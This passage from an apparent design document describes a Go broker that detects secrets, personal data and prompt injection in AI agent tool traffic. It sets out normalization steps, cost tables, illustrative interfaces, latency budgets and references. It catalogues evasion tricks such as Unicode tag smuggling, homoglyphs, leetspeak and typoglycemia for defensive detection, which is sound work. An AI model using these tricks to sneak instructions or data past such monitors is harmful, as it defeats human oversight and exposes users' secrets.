   original for forwarding and scan a copy. Source: [pkg.go.dev norm](https://pkg.go.dev/golang.org/x/text/unicode/norm), [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), [UTS #39](https://www.unicode.org/reports/tr39/).
4. **Strip invisibles.** Remove `unicode.Cf` (zero-width, bidi controls), private-use
   `Co` characters, and Unicode tag chars U+E0000–U+E007F. UTS #39's `internalSkeleton`
   removes all `Default_Ignorable_Code_Point` characters; its Email profile explicitly
   disallows bidi/format chars in local parts. Invariant exposes `unicode(msg, ["Co"])`
   as a ready-made check. Go strings are UTF-8 so UTF-16 surrogate interleaving does not apply, but strip iteratively. Source: [UTS #39 §3.3 & §4](https://www.unicode.org/reports/tr39/), [Invariant reference](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md), [AWS Security Blog — Unicode character smuggling](https://aws.amazon.com/blogs/security/defending-llm-applications-against-unicode-character-smuggling/).
5. **Homoglyph skeleton.** `eskriett/confusables.ToSkeleton` or
   `mtibben/confusables.Skeleton`; compare skeleton equality, **never** use the skeleton
   as normalized display text. Skeletons are not stable across Unicode versions, so pin
   the library commit and recompute if the Unicode tables change. Source: [UTS #39 §4](https://www.unicode.org/reports/tr39/), [eskriett](https://github.com/eskriett/confusables), [mtibben](https://github.com/mtibben/confusables).
6. **Case fold + leet + whitespace collapse.** `strings.ToLower` /
   `golang.org/x/text/cases.Fold`; map `0→o, 1→i, 3→e, 4→a, 5→s, 7→t, @→a, $→s`;
   collapse repeated separators. Source: [OWASP Cheat Sheet — normalization](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), [typoglycemia analysis, 2026](https://aicassindra.com/blogs/llm_security/llm_sec_typoglycemia.html).
7. **Typoglycemia-aware phrase matching** (only as a signal): same first/last letter and
   anagram of the interior, plus Damerau-Levenshtein budget ≤1 (≤7 chars) or ≤2 (longer)
   on words ≥5 chars, matched at phrase level with a window. Source: [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), [agnivade/levenshtein](https://github.com/agnivade/levenshtein).
8. **Scan both views.** Run secret/PII/injection detectors on raw and normalized views;
   record which view matched in the verdict evidence. Strip JSON/YAML keys before
   classifier input (this cut PIGuard's FPR on AgentDojo outputs from 20% → 6.7%).
   Source: [2026 detector evaluation](https://arxiv.org/html/2610.03448v1).

### 6.2 Cost and false-positive risks

| Step | Cost (estimate) | FP / correctness risk | Mitigation | Source |
|---|---|---|---|---|
| Recursive base64/hex decode | ~0.05–1 ms/KB | Random base64 blobs decode to garbage that may coincidentally match keywords | Require min length (gitleaks: base64 ≥16 chars, hex ≥32); depth/size caps; scan raw too | [gitleaks README](https://github.com/gitleaks/gitleaks#decoding) |
| NFKC | ~0.01–0.2 ms/KB | Compatibility changes are not reversible; can mangle legit text | Screen a copy, never rewrite forwarded input | [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html) |
| Confusable skeleton | ~0.05–0.5 ms/KB | Transitivity makes matching "overly inclusive" | Use only for equality tests, not display; per-classification allowlists | [UTS #39 §4](https://www.unicode.org/reports/tr39/) |
| Strip `Cf` / tag chars | ~0.01 ms/KB | Some scripts legitimately use ZWJ/ZWNJ | Follow UTS #39 limited-context rules or flag rather than delete | [UTS #39 §3.1.1](https://www.unicode.org/reports/tr39/) |
| Typoglycemia fuzzy | ~0.1–1 ms/KB | Edit budget on short words matches half a dictionary; benign "ignore my previous email" | Phrase-level matching, words ≥5 only, score not gate | [OWASP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html), [typoglycemia analysis, 2026](https://aicassindra.com/blogs/llm_security/llm_sec_typoglycemia.html) |
| PII regex/checksum | 0.20 ms measured | Bare 16-digit random number may pass Luhn by chance (1/10) | Require context words + checksum; Alcatraz does both | [Redacting Personal Data 2026](https://arxiv.org/html/2611.07633v1), [alcatraz how-it-works](https://github.com/hoophq/alcatraz/blob/main/docs/how-it-works.md) |

---

## 7. Recommended Go design

Three small interfaces plus a session ledger (short illustrative snippets only):

```go
type Normalizer interface {
    // Returns raw view plus bounded decoded/NFKC/skeleton/leet views.
    Views(ctx context.Context, in string) ([]View, error)
}

type FingerprintStore interface {
    Add(source, classification string, value []byte) error
    Match(value []byte) []Hit // exact, winnowing, SimHash hits with labels
}

type DLPScanner interface {
    ScanSecrets(ctx context.Context, v View) []Finding // gitleaks
    ScanPII(ctx context.Context, v View) []Finding     // alcatraz + checkdigit
}
```

Session state per `sessionID`:

```go
type TaintLedger struct {
    mu        sync.Mutex
    values    map[[32]byte]Label // SHA-256 -> {source, class, readers, integrity}
    shingles  map[uint64]Label   // winnowing fingerprints
    fragments map[Label][]string bounded concatenation buffer
    bloom     *bloom.BloomFilter // prefilter; exact map is authoritative
}
```

**Flow through the broker:** tool result → Normalizer.Views → DLPScanner → extract
salient values → FingerprintStore.Add → later tool call → Normalizer.Views →
FingerprintStore.Match + sink/recipient policy → graded decision + plain-language
explanation from matched rule IDs → hash-chained JSONL append. Source for the graded
decision shape: [RESEARCH.md §7.4](RESEARCH.md), [Invariant rules](https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md).

**Complexity & latency budget (engineering estimates; benchmark on the 4-vCPU target):**

| Stage | Complexity | Estimated p50 | Estimated p99 | Source / status |
|---|---|---|---|---|
| Normalizer views (≤5) | O(n) per view | 1–3 ms | 8–15 ms | estimate |
| gitleaks `DetectContext` | O(rules × n) with keyword skip | 0.2–3 ms/KB | 10 ms | estimate; [design](https://lookingatcomputer.substack.com/p/regex-is-almost-all-you-need) |
| Alcatraz PII | O(n) shared scans | 1–3 ms | 8 ms | 0.20 ms regex baseline [measured](https://arxiv.org/html/2611.07633v1) |
| Fingerprint lookup | O(n) winnowing + O(1) map | 0.5–2 ms | 6 ms | estimate; [winnowing](https://dl.acm.org/doi/pdf/10.1145/872757.872770) |
| Policy + decision | O(labels) | <1 ms | 2 ms | estimate |
| **Total DLP slice** | — | **~5–10 ms** | **~20–40 ms** | estimate, must verify |

Memory per active session (estimate): ledger values ≤ a few thousand entries × ~100 B
≈ hundreds of KiB; Bloom filter for 10k values at 1% FP ≈ 12 KiB (m ≈ 9.6 bits/item)
plus shingle map ≈ tens of KiB. Source for Bloom sizing math: [bloom README](https://github.com/bits-and-blooms/bloom#readme).

**Failure modes to document:** proxy-only taint under-approximates LLM-internal flows
([CaMeL §3.1](https://arxiv.org/html/2503.18813v2)); implicit/side-channel flows are out
of scope for dynamic taint tracking ([FIDES §4.4](https://arxiv.org/html/2505.23643v1));
paraphrase is not covered by shingle fingerprints (uncertain); Bloom/murmurhash collisions
must never be the sole basis for a block ([bloom README](https://github.com/bits-and-blooms/bloom#readme)).

---

## References

1. gitleaks. *detect package documentation (v8.30.1)* — https://pkg.go.dev/github.com/zricethezav/gitleaks/v8/detect
2. gitleaks. *README (configuration, decoding, composite rules, feature-complete notice)* — https://github.com/gitleaks/gitleaks#readme ; default config: https://github.com/gitleaks/gitleaks/blob/master/cmd/generate/config/main.go
3. Truffle Security. *TruffleHog README / Detector interface / AGPL licence* — https://github.com/trufflesecurity/trufflehog#readme ; https://github.com/trufflesecurity/trufflehog/blob/main/pkg/detectors/detectors.go ; https://github.com/trufflesecurity/trufflehog/blob/main/LICENSE
4. Hoophq. *Alcatraz: in-process Go PII detector* — https://github.com/hoophq/alcatraz#readme ; https://github.com/hoophq/alcatraz/blob/main/docs/entities.md ; https://github.com/hoophq/alcatraz/blob/main/docs/how-it-works.md
5. osamingo. *checkdigit (Luhn, Verhoeff, Damm)* — https://github.com/osamingo/checkdigit#readme
6. UIDAI. *Aadhaar API error handling (12 digits + Verhoeff)* — https://www.uidai.gov.in/pu/916-developer-section/data-and-downloads-section.html ; *Aadhaar Handbook* — https://www.uidai.gov.in/images/LR_Aadhaar_Handbook_2026.pdf
7. Income Tax Department, India. *How PAN is formed* — https://www.incometaxindia.gov.in/w/how-pan-is-formed-and-how-it-gets-its-unique-identity-
8. nyaruka. *phonenumbers (Go port of libphonenumber)* — https://github.com/nyaruka/phonenumbers#readme ; tags: https://github.com/nyaruka/phonenumbers/tags
9. Microsoft. *Presidio Analyzer documentation* — https://github.com/microsoft/presidio/blob/main/docs/analyzer/index.md
10. Yashwant, S. et al. *Redacting Personal Data: A Speed and Accuracy Comparison of Regex, Presidio and Hybrid Designs* (2026) — https://arxiv.org/html/2611.07633v1
11. Debenedetti, E. et al. *Defeating Prompt Injections by Design (CaMeL)* (2025) — https://arxiv.org/html/2503.18813v2
12. Costa, M. et al. *Securing AI Agents with Information-Flow Control (FIDES)* (2025) — https://arxiv.org/html/2505.23643v1
13. Invariant Labs. *Advanced Guardrails reference (flow `->`, `~>`, `pii`, `secrets`, `unicode`, `is_similar`, `count`)* — https://github.com/invariantlabs-ai/docs/blob/main/docs/mcp-scan/guardrails-reference.md
14. Schleimer, S., Wilkerson, D. S., Aiken, A. *Winnowing: Local Algorithms for Document Fingerprinting* (SIGMOD 2003) — https://dl.acm.org/doi/pdf/10.1145/872757.872770
15. Charikar, M. S. *Similarity Estimation Techniques from Rounding Algorithms* (STOC 2002) — https://dl.acm.org/doi/pdf/10.1145/509907.509965
16. Broder, A. Z. *On the Resemblance and Containment of Documents* (1997/98); MinHash overview — https://en.wikipedia.org/wiki/MinHash
17. bits-and-blooms. *bloom (Go)* — https://github.com/bits-and-blooms/bloom#readme
18. mfonda. *simhash (Go)* — https://github.com/mfonda/simhash ; dgryski. *go-minhash* — https://github.com/dgryski/go-minhash ; ekzhu. *minhash-lsh* — https://github.com/ekzhu/minhash-lsh ; cespare. *xxhash* — https://github.com/cespare/xxhash
19. Unicode Consortium. *UTS #39: Unicode Security Mechanisms* (v18.0.0, 2026-08-27) — https://www.unicode.org/reports/tr39/
20. Go authors. *golang.org/x/text/unicode/norm* (v0.44.0, Unicode 17.0.0) — https://pkg.go.dev/golang.org/x/text/unicode/norm
21. eskriett. *confusables (Go)* — https://github.com/eskriett/confusables ; mtibben. *confusables (Go)* — https://github.com/mtibben/confusables
22. OWASP. *LLM Prompt Injection Prevention Cheat Sheet (normalization, typoglycemia, invisible chars)* — https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html
23. OWASP. *LLM01:2025 Prompt Injection (exfil scenarios)* — https://genai.owasp.org/llmrisk/llm01-prompt-injection/
24. Willison, S. *The lethal trifecta for AI agents* — https://simonw.substack.com/p/the-lethal-trifecta-for-ai-agents ; *Google agent-security summary* — https://simonwillison.net/2025/Jun/15/ai-agent-security/
25. Liu, Z. et al. *Passing the Test You Trained On* (2026; format/metadata FPR effect) — https://arxiv.org/html/2610.03448v1
26. knights-analytics. *hugot (Go transformer pipelines, NER)* — https://github.com/knights-analytics/hugot#readme ; yalue. *onnxruntime_go* — https://github.com/yalue/onnxruntime_go ; mackross. *gonnx BERT-NER example* — https://github.com/mackross/gonnx/tree/main/examples/bert_ner
27. agnivade. *levenshtein (Go)* — https://github.com/agnivade/levenshtein ; sahilm. *fuzzy* — https://github.com/sahilm/fuzzy ; lithammer. *fuzzysearch* — https://github.com/lithammer/fuzzysearch
28. dlclark. *regexp2 (Go, .NET-style lookahead)* — https://github.com/dlclark/regexp2
29. Belgavi.AI Lab. *Typoglycemia and Character-Level Attacks* (2026) — https://aicassindra.com/blogs/llm_security/llm_sec_typoglycemia.html
30. AWS Security Blog. *Defending LLM applications against Unicode character smuggling* (2025) — https://aws.amazon.com/blogs/security/defending-llm-applications-against-unicode-character-smuggling/
31. This repository. *General literature review* — [RESEARCH.md](RESEARCH.md)
